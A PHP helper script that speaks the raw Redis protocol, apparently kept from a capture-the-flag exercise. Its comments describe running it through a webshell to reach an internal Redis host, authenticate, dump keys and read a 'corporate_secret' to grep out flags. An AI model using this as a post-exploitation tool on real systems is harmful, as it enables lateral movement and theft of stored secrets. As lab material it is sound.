<?php
/** redis_resp.php —— 无 redis-cli 环境下的通用 Redis 探针(b-03 沉淀)
 *
 * 用法(经 webshell/容器内 php 执行):
 *   php redis_resp.php [host] [auth] [command]
 *   php redis_resp.php 172.20.0.3 12345678 "GET corporate_secret"
 *   php redis_resp.php 172.20.0.3 12345678 "KEYS *"
 *   php redis_resp.php 172.20.0.3 '' "INFO keyspace"   # 无密码场景
 *
 * 要点:
 * - stream_socket_client 手写 RESP;AUTH 后先 drain 再发命令(各自 usleep 缓冲)
 * - 输出含 RESP 原始帧($42\r\nflag{...}\r\n),grep flag{ 即可
 */
$host = $argv[1] ?? '127.0.0.1';
$auth = $argv[2] ?? '';
$cmd  = $argv[3] ?? 'PING';

$fp = @stream_socket_client("tcp://$host:6379", $errno, $errstr, 4);
if (!$fp) { fwrite(STDERR, "connect fail: $errstr\n"); exit(1); }
stream_set_timeout($fp, 2);

function drain($fp) {
    $r = '';
    while (!feof($fp)) {
        $c = @fread($fp, 4096);
        if ($c === '' || $c === false) break;
        $r .= $c;
    }
    return $r;
}

if ($auth !== '') {
    fwrite($fp, "AUTH $auth\r\n");
    usleep(150000);
    $a = drain($fp);
    if (strpos($a, '+OK') === false) { fwrite(STDERR, "AUTH 失败: " . trim($a) . "\n"); exit(1); }
}
fwrite($fp, $cmd . "\r\n");
usleep(150000);
echo drain($fp);
